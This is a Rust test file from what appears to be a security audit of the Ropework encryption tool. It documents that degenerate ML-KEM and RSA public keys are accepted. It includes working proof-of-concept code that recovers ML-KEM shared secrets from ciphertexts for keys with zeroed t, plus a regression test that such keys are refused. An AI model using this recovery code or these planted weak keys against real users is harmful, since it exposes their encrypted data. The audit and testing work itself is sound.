//! RW-AUDIT-05: public keys are only checked by one trial encapsulation, so degenerate KEM
//! keys are accepted, and their stanza secrets can be read by anyone who sees the file.
//!
//! `PublicKey::check` (keys.rs) says "Using each key-sharing part once confirms that all
//! four are valid". It confirms they parse. Two examples, both accepted:
//!
//! * an ML-KEM-1024 key whose vector t is all zeros: the ciphertext then carries the message
//!   m almost in the clear, and the shared secret is SHA3-512(m || H(ek))[..32];
//! * an RSA "modulus" that is a 3072-bit prime: anyone computes d = e^-1 mod (p - 1).
//!   (audit/poc/f05_rsa_prime_modulus.py decrypts c3 from a real `ropework encrypt` file.)
//!
//! Who can exploit it: whoever controls the bytes of a recipient's public key and wants the
//! sender to believe four KEMs protect a stanza when fewer do (a malicious or compromised
//! key generator, a malicious recipient, a "recovery key" supplied through
//! ROPEWORK_RECOVERY). Card self-signatures don't help: the owner signs whatever key they
//! made. Low severity: it needs control of a key the sender already trusts.

use ml_kem::kem::KeyExport;
use ml_kem::ml_kem_1024::EncapsulationKey;
use ropework_audit::*;
use ropework_core::{PublicKey, SecretKey, encrypt};
use sha3::{Digest, Sha3_256, Sha3_512};

const Q: u32 = 3329;

fn weak_ml_kem(pk: &mut [u8]) {
    // ek = ByteEncode12(t) (1536 bytes) || rho (32 bytes). Zero t, keep rho.
    pk[PK_ML_KEM.start..PK_ML_KEM.start + 1536].fill(0);
}

/// Recover the ML-KEM-1024 shared secret from a ciphertext for a key with t = 0, without
/// any private key. v = Compress5(e2 + Decompress1(m)), so each bit of m is the rounding
/// of v.
fn recover_ml_kem_secret(ek: &[u8], ct: &[u8]) -> [u8; 32] {
    let c2 = &ct[1408..1568]; // du = 11: 4 * 352 bytes of u, then dv = 5: 160 bytes of v
    let mut m = [0u8; 32];
    for i in 0..256 {
        let mut y = 0u32;
        for b in 0..5 {
            let bit = 5 * i + b;
            y |= u32::from((c2[bit / 8] >> (bit % 8)) & 1) << b;
        }
        let x = (Q * y + 16) / 32; // Decompress5
        let bit = ((2 * x + Q / 2) / Q) & 1; // Compress1
        m[i / 8] |= (bit as u8) << (i % 8);
    }
    let h = Sha3_256::digest(ek);
    let g = Sha3_512::digest([&m[..], &h[..]].concat());
    g[..32].try_into().unwrap()
}

fn prime_modulus() -> Vec<u8> {
    let hex = include_str!("../fixtures/prime3072.hex").trim();
    (0..hex.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&hex[i..i + 2], 16).unwrap())
        .collect()
}

#[test]
fn poc_ml_kem_key_with_zero_t_leaks_its_secret_to_anyone() {
    let key = SecretKey::generate().unwrap();
    let mut pk = raw_public(&key);
    weak_ml_kem(&mut pk);
    let ek_bytes = pk[PK_ML_KEM].to_vec();
    let ek = EncapsulationKey::new(ek_bytes.as_slice().try_into().unwrap()).unwrap();
    assert_eq!(ek.to_bytes().as_slice(), ek_bytes.as_slice());
    let mut rng = Rng(5);
    for _ in 0..20 {
        let m: [u8; 32] = rng.bytes(32).try_into().unwrap();
        let (ct, secret) = ek.encapsulate_deterministic(&m.into());
        let shared: [u8; 32] = secret.into();
        assert_eq!(recover_ml_kem_secret(&ek_bytes, ct.as_slice()), shared);
    }
}

#[test]
fn poc_ropework_accepts_and_encrypts_to_degenerate_keys() {
    let key = SecretKey::generate().unwrap();
    let mut pk = raw_public(&key);
    weak_ml_kem(&mut pk);
    pk[PK_RSA].copy_from_slice(&prime_modulus());
    let weak = PublicKey::from_bytes(&[BARE_PREFIX.as_slice(), &pk].concat())
        .expect("Ropework accepts the key");
    let file = encrypt(&weak, b"protected by four KEMs, supposedly").unwrap();
    // The ML-KEM secret in the file's stanza is now public knowledge.
    let c1 = &file[START..START + ML_KEM_CT];
    let s1 = recover_ml_kem_secret(&pk[PK_ML_KEM], c1);
    println!("ML-KEM secret recovered from the file alone: {:02x?}", &s1[..8]);
    // And the fingerprint and card machinery have nothing to say about it.
    assert_eq!(weak.fingerprint().len(), 79);
}

#[test]
fn regression_degenerate_keys_are_refused() {
    let key = SecretKey::generate().unwrap();
    let mut a = raw_public(&key);
    weak_ml_kem(&mut a);
    assert!(PublicKey::from_bytes(&[BARE_PREFIX.as_slice(), &a].concat()).is_err());
    let mut b = raw_public(&key);
    b[PK_RSA].copy_from_slice(&prime_modulus());
    assert!(PublicKey::from_bytes(&[BARE_PREFIX.as_slice(), &b].concat()).is_err());
}
